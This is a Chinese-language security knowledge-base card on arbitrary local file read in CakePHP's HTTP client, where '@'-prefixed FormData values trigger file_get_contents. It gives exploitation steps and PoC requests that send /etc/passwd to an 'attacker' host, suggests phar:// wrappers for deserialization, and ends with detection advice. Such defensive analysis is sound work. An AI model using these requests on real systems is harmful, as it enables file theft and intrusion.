---
id: web-php-framework-cakephp-http-client-formdata-at-file-read
title: CakePHP HTTP 客户端 FormData 的 @ 前缀文件上传语义：data[test]=@/etc/passwd 经 addFile→file_get_contents 任意本地文件读取并发往外控 URL
type: scenario
domain: web
path: web/php/framework
technique: cakephp-http-client-formdata-at-file-read
tags:
- web
- php
- cakephp
- framework
- formdata
- arbitrary-file-read
- file-get-contents
- stream-wrapper
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1409
  verified_at: '2026-12-20T06:18:51+08:00'
  notes: 已对照原文核对 CakePHP Http\Client→FormData addMany/add 的 @ 分支→addFile→file_get_contents 与 finfo->file 调用链及 data[test]=@/etc/passwd 外带；未实测
url: /docs/web/php/framework/web-php-framework-cakephp-http-client-formdata-at-file-read/
draft: false
kb_aliases:
- CakePHP FormData @ 文件读取
- data[test]=@ 任意文件读取
- CakePHP Http 客户端 file_get_contents
- CURLOPT_SAFE_UPLOAD 风格 @ 上传
- CakePHP 本地文件泄露
---

## 一句话结论

当应用用 CakePHP 的 `Http\Client` 按用户给定的 HTTP 方法和 `data` 数组发起请求时，`data` 里的字符串值若以 `@` 开头会被 `Cake\Http\FormData::add()` 当作“文件上传”，进入 `addFile()` 后对去掉 `@` 的路径执行 `file_get_contents()`（并用 `finfo->file()` 取 MIME）；攻击者提交 `data[x]=@/etc/passwd` 即可让服务端读取任意本地文件并作为请求体发往攻击者控制的 `url`，实现任意文件读取/外带，同时获得一个可控的流包装器路径（可接 `phar://` 等）作为后续利用触发面。

## 原理

- **调用链**：控制器 `httpclient($method, $url, $headers, $data)` → `Cake\Http\Client->{$method}($url, $data, $options)` → `Request::body($data)`；当 `$data` 是数组时交给 `Cake\Http\FormData::addMany($data)`，逐项调用 `add($name, $value)`。
- **`@` 自动转文件上传**：`FormData::add()` 中 `is_string($value) && strlen($value) && $value[0] === '@'` 分支（仿旧 curl `CURLOPT_SAFE_UPLOAD=false` 时的 `@file` 上传语义，仅触发 E_USER_DEPRECATED 警告）会调用 `addFile($name, $value)`。
- **路径可控的 file_get_contents**：`addFile()` 的字符串分支 `$value = substr($value, 1); $filename = basename($value); $content = file_get_contents($value); $contentType = $finfo->file($value);` —— 文件路径完全来自用户数据，`file_get_contents` 与 `finfo->file` 都会被执行。
- **外带通道**：读出的 `$content` 被组装进 multipart 请求体发送到 `$url`；只要 `$url` 指向攻击者控制的服务器，文件内容（如 `/etc/passwd`、Apache 配置、源码）就出现在攻击者收到的请求日志里，无需应用回显。
- **为什么成立**：Web 层只限制 `url` 的 scheme 为 `http/https`、HTTP 方法在 GET/POST/PUT/DELETE/PATCH 内，却把用户可控的 `data` 数组原样交给客户端库；客户端库把“数组 + `@` 前缀字符串”解释成“本地文件上传”，等价于把 `file_get_contents` 的参数交给攻击者。
- **边界**：较新 CakePHP 版本若移除/改变 `@` 自动上传语义则该分支不生效，需按目标版本验证；应用若先对 data 做字符串化或过滤 `@` 前缀也会失效。

## 触发条件

- 应用使用 CakePHP `Http\Client`，将用户可控数组作为 `$data` 传入 `post/put/patch/delete`（或任意会走 `Request::body($data)` 的方法）。
- 目标版本的 `Cake\Http\FormData::add()` 保留 `@` 开头的字符串转 `addFile()` 的分支。
- 应用对 `url` 的校验较弱（如只限定 `http/https`），且允许服务端向攻击者可控地址发起请求。
- 目标进程对想读取的文件有读权限（如 Web 进程可读 `/etc/passwd`、配置与源码）。

## 利用步骤

1. 找到把用户可控数组作为请求数据传给 `Http\Client` 的入口（本例 `?data[test]=...` 注入 `$data`，配合 `?url=` 与 POST 等方法触发非 GET 分支）。
2. 发送 `POST /?url=http://attacker/&data[test]=@/etc/passwd`；服务端 `FormData::addFile()` 读 `/etc/passwd` 作为上传文件内容，随 multipart 请求发往 attacker。
3. 在 attacker 服务器读取请求体得到文件内容；重复读取 `/etc/apache2/sites-enabled/000-default.conf` 等确认 Web 根目录、配置与源码路径（例如读源码找缓存目录与反序列化点）。
4. 若要继续利用，把 `@` 后换成任意 stream wrapper 路径（如 `@phar:///…/body.cache`、`@php://filter/...`）即可把该 `file_get_contents` 变成反序列化/编码读取触发面（见关联卡）。

## PoC

```http
POST /?url=http://attacker/&data[test]=@/etc/passwd HTTP/1.1
Host: target
Content-Length: 0
```

attacker 收到的 multipart 请求体中 `test` 字段内容即 `/etc/passwd`。

```http
POST /?url=http://attacker/&data[test]=@/var/www/html/tmp/cache/mycache/<ip>/<md5>/body.cache HTTP/1.1
```

（`@` 后接 `phar://…` 等流包装器即可作为 phar 反序列化触发点。）

## 变体与关联

- 关联：[[web-php-deserialization-http-cache-phar-file-get-contents-monolog-rce]]（本缺陷提供可控 `file_get_contents` 参数，与响应缓存写 phar 组合成 RCE 链）。
- 触发面：[[web-php-deserialization-finfo-file-buffer-mime-content-type-phar-trigger]]（`addFile` 里同时调用 `finfo->file($value)`，也是 phar 元数据反序列化触发面）。
- 同类旧语义：curl `CURLOPT_SAFE_UPLOAD=false` 的 `@file` 上传、`curl_file_create`、CakePHP FormData `@` 分支（文章按 CURLOPT_SAFE_UPLOAD 的实现类比）。
- 变体：`data` 嵌套数组经 `addRecursive` 展开；`@php://filter/...` 读编码流；若响应/错误回显可省去外带。
- 边界：CakePHP 升级移除 `@` 自动上传、应用过滤 `@` 前缀或对 data 只接受字符串时失效；服务端无出网能力时无法外带。

## 检测与防御

- **输入处理**：不要把用户可控数组直接作为 `Http\Client` 的 `$data`；对 `data` 做白名单/类型校验，拒绝以 `@` 开头的字符串值。
- **框架与出站**：升级 CakePHP 至移除/收紧 `@` 文件上传语义的版本；对用户可控 `url` 做 SSRF 校验（解析 IP、限制内网/回环），出站走白名单代理。
- **检测**：请求参数中出现 `data[...]=@`、`%40`、`phar://`、`file://`、`php://` 等前缀；应用向陌生外部域发送 multipart 请求；同一请求内 `url` 指向攻击者而 `data` 含本地路径。
